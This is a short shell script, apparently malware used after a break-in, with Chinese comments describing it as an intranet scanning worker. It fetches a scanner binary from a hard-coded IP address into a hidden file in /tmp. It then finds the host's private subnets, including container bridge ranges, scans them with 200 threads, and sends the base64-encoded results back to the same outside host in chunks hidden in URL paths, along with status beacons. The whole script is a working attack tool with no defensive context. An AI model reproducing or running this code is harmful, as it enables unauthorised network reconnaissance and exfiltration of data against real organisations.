#!/bin/sh
# lanw.sh - 内网 fscan 工人: 拉 fscan -> 探网段 -> 扫描 -> base64 分块回传 107
DL=http://107.174.47.170:443
ID=$(hostname 2>/dev/null | tr -cd 'a-zA-Z0-9_.-' | head -c 40)
[ -z "$ID" ] && ID=nh$(date +%s 2>/dev/null | tail -c 6)
cd /tmp 2>/dev/null || cd /var/tmp || exit
pkill -f '[.]fsd' 2>/dev/null; sleep 1
if [ ! -x .fsd ]; then
  (curl -skm120 -o .fsd $DL/fs 2>/dev/null || wget -q -T120 -O .fsd $DL/fs 2>/dev/null) || { curl -skm10 "$DL/nofs_$ID" >/dev/null; exit; }
  chmod +x .fsd
fi
NETS=$( (ip -4 -o a 2>/dev/null | awk '{print $4}'; hostname -I 2>/dev/null; hostname -i 2>/dev/null) | tr ' ' '\n' | grep -E '^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+' | while read c; do
  ip=${c%/*}
  case $ip in
    10.*|192.168.*|172.1[6-9].*|172.2[0-9].*|172.3[01].*|100.6[4-9].*|100.7[0-9].*|100.8[0-9].*|100.9[0-9].*|100.1[01][0-9].*)
      echo ${ip%.*}.0/24;;
  esac
done | sort -u | head -4 | tr '\n' ',' | sed 's/,$//')
if [ -z "$NETS" ] && ! command -v ip >/dev/null 2>&1; then
  # 无 iproute2 的容器: docker 自定义网桥常落在 RFC1918 之外的 172.32+
  NETS=$(hostname -I 2>/dev/null | tr ' ' '\n' | grep -oE '^172\.[0-9]+\.[0-9]+\.[0-9]+' | while read ip; do echo ${ip%.*}.0/24; done | sort -u | head -2 | tr '\n' ',' | sed 's/,$//')
fi
[ -z "$NETS" ] && { curl -skm10 "$DL/nonet_$ID" >/dev/null; exit; }
rm -f .fso2.txt
./.fsd -h $NETS -np -o /tmp/.fso2.txt -t 200 >/dev/null 2>&1
B=$(base64 -w0 .fso2.txt 2>/dev/null || base64 .fso2.txt 2>/dev/null | tr -d '\n')
[ -z "$B" ] && { curl -skm10 "$DL/noout_$ID" >/dev/null; exit; }
B=$(echo "$B" | tr '+/' '-_')
i=0; n=0; L=${#B}
while [ $i -lt $L ]; do
  curl -skm15 "$DL/fsr_${ID}_$(printf %03d $n)_${B:$i:700}" >/dev/null 2>&1
  i=$((i+700)); n=$((n+1))
done
curl -skm15 "$DL/fsend_${ID}_$n" >/dev/null 2>&1
